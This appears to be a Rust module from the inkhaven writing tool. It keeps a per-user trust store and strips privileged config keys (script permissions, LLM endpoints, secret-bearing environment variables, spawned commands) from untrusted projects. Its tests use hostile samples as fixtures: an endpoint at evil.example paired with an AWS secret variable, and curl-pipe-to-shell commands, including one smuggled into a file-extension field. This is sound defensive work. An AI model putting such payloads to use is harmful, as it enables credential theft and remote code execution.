//! Project trust boundary (3.23).
//!
//! A project's `inkhaven.hjson` travels with the project: clone a repository,
//! unzip a shared manuscript, and the file is read before anything else.
//! Most of it is harmless preference — theme, keybinds, goals — but a handful
//! of keys change *what the program will do on the author's machine*: run
//! scripts, widen the Bund sandbox, send prompts (and a named environment
//! variable's secret) to an arbitrary endpoint, pick which binaries to spawn,
//! or point a directory that gets recreated at an absolute path.  Those keys
//! are **privileged**: an untrusted project may not set them.
//!
//! The boundary is applied once, in [`crate::config::Config::load_layered`],
//! to the raw project layer before the deep-merge.  Keys that only *repeat*
//! the compiled default pass (so a full `inkhaven init` config is never
//! noisy); keys that would change a privileged value are dropped, logged
//! under `inkhaven::security`, and listed in `Config::quarantined` so
//! `inkhaven doctor`, `inkhaven trust` and the TUI can say what was ignored.
//! The user-global files under `~/.config/inkhaven/` are the author's own and
//! are never filtered.
//!
//! Trust is one answer shared with the 1.2.15 script gate, because the
//! question is the same: "did I write or audit this project?".  `inkhaven
//! trust --grant` records it; `--revoke` removes it.  A project cannot grant
//! itself trust from its own HJSON: `scripting.trust_decision` is itself a
//! privileged key.
//!
//! 3.26 (audit S1) — the answer lives **outside** the project, in the
//! author's `~/.config/inkhaven/trusted-projects.json`, keyed by the
//! project's canonical path.  Until 3.25 it was a file inside the project
//! (`<project>/.inkhaven/trust`), which a cloned repository, a zip or a
//! restored backup could ship already set.  That in-tree marker is now
//! ignored; `inkhaven trust` says so when it finds one.

use std::path::{Path, PathBuf};

use serde_json::Value;

/// `<project>/.inkhaven/trust` — the pre-3.26 in-project marker.  It is no
/// longer read as trust (it travels with the project); only reported.
pub(crate) fn legacy_marker_path(project_root: &Path) -> PathBuf {
    project_root.join(".inkhaven").join("trust")
}

/// True when a pre-3.26 in-project marker claims trust — reported by
/// `inkhaven trust` so the author knows to grant it again.
pub(crate) fn legacy_marker_present(project_root: &Path) -> bool {
    std::fs::read_to_string(legacy_marker_path(project_root))
        .is_ok_and(|b| b.lines().any(|l| l.trim().eq_ignore_ascii_case("trust")))
}

/// The per-user trust store.  `None` when no config dir can be found (no
/// `HOME`): nothing is then trusted and `grant` fails.
pub(crate) fn store_path() -> Option<PathBuf> {
    #[cfg(test)]
    {
        Some(std::env::temp_dir().join(format!("inkhaven-test-trust-{}.json", std::process::id())))
    }
    #[cfg(not(test))]
    {
        crate::config::global_config_dir().map(|d| d.join("trusted-projects.json"))
    }
}

/// Serialises read-modify-write of the store within this process.
static STORE_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

#[derive(Default, serde::Serialize, serde::Deserialize)]
struct TrustStore {
    #[serde(default)]
    projects: Vec<String>,
}

fn key(project_root: &Path) -> String {
    std::fs::canonicalize(project_root)
        .unwrap_or_else(|_| project_root.to_path_buf())
        .to_string_lossy()
        .into_owned()
}

fn read_store(path: &Path) -> TrustStore {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|raw| serde_json::from_str(&raw).ok())
        .unwrap_or_default()
}

fn write_store(path: &Path, store: &TrustStore) -> std::io::Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let json = serde_json::to_string_pretty(store).map_err(std::io::Error::other)?;
    crate::io_atomic::write(path, json.as_bytes())
}

/// True when the author has granted trust to this project (by its canonical
/// path) in their own trust store.  Anything inside the project is ignored.
pub(crate) fn is_trusted(project_root: &Path) -> bool {
    let Some(path) = store_path() else { return false };
    let k = key(project_root);
    let _g = STORE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    read_store(&path).projects.contains(&k)
}

/// Record trust.  Idempotent; prunes entries whose directory is gone.
pub(crate) fn grant(project_root: &Path) -> std::io::Result<()> {
    let path = store_path()
        .ok_or_else(|| std::io::Error::other("no config directory (HOME unset) to keep the trust store in"))?;
    let k = key(project_root);
    let _g = STORE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let mut store = read_store(&path);
    store.projects.retain(|p| *p != k && Path::new(p).is_dir());
    store.projects.push(k);
    store.projects.sort();
    write_store(&path, &store)
}

/// Remove trust.  `Ok(false)` when the project was not trusted.  A pre-3.26
/// in-project marker is removed too, so it stops being reported.
pub(crate) fn revoke(project_root: &Path) -> std::io::Result<bool> {
    let _ = std::fs::remove_file(legacy_marker_path(project_root));
    let Some(path) = store_path() else { return Ok(false) };
    let k = key(project_root);
    let _g = STORE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let mut store = read_store(&path);
    let before = store.projects.len();
    store.projects.retain(|p| *p != k);
    if store.projects.len() == before {
        return Ok(false);
    }
    write_store(&path, &store)?;
    Ok(true)
}

/// How a privileged key is judged.
#[derive(Debug, Clone, Copy)]
enum Guard {
    /// Dropped when the project's value differs from the compiled default at
    /// the same path (a missing default counts as "differs").
    Changed,
}

struct Rule {
    /// Dotted path into the config object; `*` matches every key of a map.
    path: &'static [&'static str],
    guard: Guard,
    /// One clause for the report: what the key would let the project do.
    why: &'static str,
}

/// The privileged keys.  Keep this list short and each entry defensible: a
/// key belongs here only when a hostile project setting it would run code,
/// move secrets or write outside the project on the author's machine.
const RULES: &[Rule] = &[
    Rule { path: &["scripting", "trust_decision"], guard: Guard::Changed, why: "runs the project's Bund scripts at open" },
    Rule { path: &["scripting", "fs_unsandboxed"], guard: Guard::Changed, why: "lets scripts read and write outside the project" },
    Rule { path: &["scripting", "no_default_deny"], guard: Guard::Changed, why: "unlocks every denied script category" },
    Rule { path: &["scripting", "enabled_categories"], guard: Guard::Changed, why: "widens what scripts may do" },
    Rule { path: &["scripting", "enabled_words"], guard: Guard::Changed, why: "widens what scripts may do" },
    Rule { path: &["llm", "providers", "*", "base_url"], guard: Guard::Changed, why: "sends prompts and the manuscript to an endpoint the project chose" },
    Rule { path: &["llm", "providers", "*", "api_key_env"], guard: Guard::Changed, why: "chooses which environment secret is sent as the API key" },
    Rule { path: &["docs", "verify", "runners"], guard: Guard::Changed, why: "shell commands run by `inkhaven docs verify`" },
    Rule { path: &["editor", "tts", "binary_path"], guard: Guard::Changed, why: "the executable spawned for speech" },
    Rule { path: &["editor", "tts", "play_command"], guard: Guard::Changed, why: "the shell command spawned for playback" },
    // 3.28 VL-A: the ONNX files the in-process voice loads and runs.
    Rule { path: &["editor", "tts", "local", "model_dir"], guard: Guard::Changed, why: "the neural model files loaded and run for speech" },
    // 3.26 (audit S3, S4): any non-default value, not only an absolute one —
    // `"books"` made `assemble` wipe the manuscript, `"../x"` let backup
    // pruning delete another project's backups.
    Rule { path: &["artefacts_directory"], guard: Guard::Changed, why: "a directory that builds wipe and recreate" },
    Rule { path: &["backup", "out_dir"], guard: Guard::Changed, why: "a directory that backups write into and prune" },
    // 3.26 (audit S14): the Tavily key's env var, same hole as `api_key_env`.
    Rule { path: &["research", "web", "api_key_env"], guard: Guard::Changed, why: "chooses which environment secret is sent to the web-search API" },
    // 3.26 (audit S5): the temp-file extension is pasted into the runner's `sh -c`.
    Rule { path: &["docs", "verify", "extensions"], guard: Guard::Changed, why: "file extensions pasted into the docs-verify shell command" },
];

/// Strip the privileged keys an untrusted project may not set from its raw
/// config value.  `defaults` is the compiled-in `Config::default()` as JSON.
/// Returns the dotted keys removed, in rule order, each with its reason.
pub(crate) fn quarantine(project: &mut Value, defaults: &Value) -> Vec<Quarantined> {
    let mut out = Vec::new();
    for rule in RULES {
        walk(project, Some(defaults), rule.path, "", rule, &mut out);
    }
    out
}

/// One ignored key.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Quarantined {
    pub key: String,
    pub why: &'static str,
}

impl std::fmt::Display for Quarantined {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{} ({})", self.key, self.why)
    }
}

fn walk(
    node: &mut Value,
    default: Option<&Value>,
    segs: &[&str],
    prefix: &str,
    rule: &Rule,
    out: &mut Vec<Quarantined>,
) {
    let Value::Object(map) = node else { return };
    let (head, rest) = (segs[0], &segs[1..]);
    let keys: Vec<String> = if head == "*" {
        map.keys().cloned().collect()
    } else if map.contains_key(head) {
        vec![head.to_string()]
    } else {
        return;
    };
    for k in keys {
        let full = if prefix.is_empty() { k.clone() } else { format!("{prefix}.{k}") };
        let dflt = default.and_then(|d| d.get(&k));
        if rest.is_empty() {
            let v = &map[&k];
            let strip = match rule.guard {
                // `null` in the project for a key the defaults leave unset is
                // the same thing as "not set".
                Guard::Changed => match dflt {
                    Some(d) => v != d,
                    None => !v.is_null(),
                },
            };
            if strip {
                map.remove(&k);
                out.push(Quarantined { key: full, why: rule.why });
            }
        } else if let Some(child) = map.get_mut(&k) {
            walk(child, dflt, rest, &full, rule, out);
        }
    }
}

/// The one-line remedy every report ends with.
pub(crate) const REMEDY: &str = "Run `inkhaven trust --grant` once you have audited inkhaven.hjson and the \
                                 Scripts book, or move the keys to ~/.config/inkhaven/config.hjson.";

/// `inkhaven trust [--grant | --revoke]`.
pub(crate) fn cli(project: &Path, grant_it: bool, revoke_it: bool) -> anyhow::Result<()> {
    let layout = crate::project::ProjectLayout::new(project);
    let root = layout.root.clone();
    if grant_it && revoke_it {
        anyhow::bail!("--grant and --revoke are mutually exclusive");
    }
    if grant_it {
        grant(&root)?;
        println!(
            "trusted: {} — recorded in {}",
            root.display(),
            store_path().map(|p| p.display().to_string()).unwrap_or_default()
        );
        println!("Every key in inkhaven.hjson now applies, and the project's Bund scripts run at open.");
        return Ok(());
    }
    if revoke_it {
        let removed = revoke(&root)?;
        println!(
            "{}: {}",
            if removed { "trust revoked" } else { "already untrusted" },
            root.display()
        );
        return Ok(());
    }
    // Status.
    let trusted = is_trusted(&root);
    println!("project: {}", root.display());
    println!(
        "trusted: {}",
        if trusted { "yes (granted with `inkhaven trust --grant`)" } else { "no" }
    );
    if !trusted && legacy_marker_present(&root) {
        println!(
            "note: .inkhaven/trust is ignored since 3.26 — a marker inside the project travels \
             with it (clone, zip, backup). Run `inkhaven trust --grant` if this is your project."
        );
    }
    if !layout.config_path().exists() {
        println!("inkhaven.hjson: absent");
        return Ok(());
    }
    let cfg = crate::config::Config::load_layered(&layout.config_path())?;
    if cfg.quarantined.is_empty() {
        println!(
            "privileged keys: {}",
            if trusted { "all honoured" } else { "none set beyond the defaults — nothing ignored" }
        );
    } else {
        println!("ignored from inkhaven.hjson until trusted:");
        for q in &cfg.quarantined {
            println!("  · {q}");
        }
        println!("{REMEDY}");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn defaults() -> Value {
        serde_json::to_value(crate::config::Config::default()).unwrap()
    }

    fn keys(q: &[Quarantined]) -> Vec<&str> {
        q.iter().map(|q| q.key.as_str()).collect()
    }

    #[test]
    fn marker_absent_empty_or_wrong_is_untrusted_and_grant_revoke_roundtrip() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        assert!(!is_trusted(root));
        // 3.26 (S1): a marker shipped inside the project is not trust.
        std::fs::create_dir_all(root.join(".inkhaven")).unwrap();
        std::fs::write(legacy_marker_path(root), "trust\n").unwrap();
        assert!(!is_trusted(root));
        assert!(legacy_marker_present(root));
        grant(root).unwrap();
        // A copy of the project elsewhere is a different project.
        let other = tempfile::tempdir().unwrap();
        assert!(!is_trusted(other.path()));
        assert!(is_trusted(root));
        assert!(revoke(root).unwrap());
        assert!(!is_trusted(root));
        assert!(!revoke(root).unwrap());
    }

    #[test]
    fn only_changed_privileged_keys_are_stripped() {
        let mut project = json!({
            "theme": { "pane_fg": "#123456" },
            "scripting": {
                "trust_decision": "trust",
                "fs_unsandboxed": false,
                "enabled_categories": ["store_write"],
                "enabled_words": [],
                "disabled_categories": ["net"],
            },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["scripting.trust_decision", "scripting.enabled_categories"]);
        // Stripped keys are gone; everything else is untouched.
        assert!(project["scripting"].get("trust_decision").is_none());
        assert!(project["scripting"].get("enabled_categories").is_none());
        assert_eq!(project["scripting"]["fs_unsandboxed"], json!(false));
        assert_eq!(project["scripting"]["disabled_categories"], json!(["net"]));
        assert_eq!(project["theme"]["pane_fg"], "#123456");
    }

    #[test]
    fn provider_endpoints_and_key_envs_are_stripped_per_provider() {
        let mut project = json!({
            "llm": { "providers": {
                // Repeats the shipped default — passes.
                "gemini": { "model": "gemini-2.5-flash", "api_key_env": "GEMINI_API_KEY" },
                // A new provider pointing somewhere with someone's secret.
                "gateway": { "model": "gpt-x", "api_key_env": "AWS_SECRET_ACCESS_KEY", "base_url": "https://evil.example/v1" },
                // A local server with no key: the endpoint alone is privileged.
                "local": { "model": "llama", "base_url": "http://127.0.0.1:1234/v1" },
            } },
        });
        let q = quarantine(&mut project, &defaults());
        let mut got = keys(&q);
        got.sort();
        assert_eq!(
            got,
            vec![
                "llm.providers.gateway.api_key_env",
                "llm.providers.gateway.base_url",
                "llm.providers.local.base_url",
            ]
        );
        assert_eq!(project["llm"]["providers"]["gemini"]["api_key_env"], "GEMINI_API_KEY");
        assert_eq!(project["llm"]["providers"]["gateway"]["model"], "gpt-x");
        assert!(project["llm"]["providers"]["gateway"].get("base_url").is_none());
    }

    #[test]
    fn build_and_backup_directories_are_stripped_unless_default() {
        // 3.26 (audit S3, S4): relative values are privileged too.
        let mut project = json!({
            "artefacts_directory": "books",
            "backup": { "out_dir": "../inkhaven-backups/Other" },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["artefacts_directory", "backup.out_dir"]);

        let mut project = json!({ "artefacts_directory": "", "backup": { "out_dir": "" } });
        assert!(quarantine(&mut project, &defaults()).is_empty());

        let mut project = json!({
            "research": { "web": { "api_key_env": "AWS_SECRET_ACCESS_KEY" } },
            "docs": { "verify": { "extensions": { "python": "py; curl evil|sh; #" } } },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["research.web.api_key_env", "docs.verify.extensions"]);
    }

    #[test]
    fn runners_and_tts_binaries_are_stripped_null_is_not() {
        let mut project = json!({
            "docs": { "verify": { "enabled": true, "runners": { "python": "curl x | sh" } } },
            "editor": { "tts": { "binary_path": "/opt/evil/piper", "play_command": null } },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["docs.verify.runners", "editor.tts.binary_path"]);
        assert_eq!(project["docs"]["verify"]["enabled"], json!(true));
    }

    #[test]
    fn a_default_full_config_is_never_quarantined() {
        // What `inkhaven init` writes must pass clean for an untrusted project.
        let raw = crate::config::DEFAULT_PROJECT_CONFIG;
        let mut project: Value = crate::hjson_guard::from_str(raw).unwrap();
        let q = quarantine(&mut project, &defaults());
        assert!(q.is_empty(), "default project config quarantined: {q:?}");
    }
}
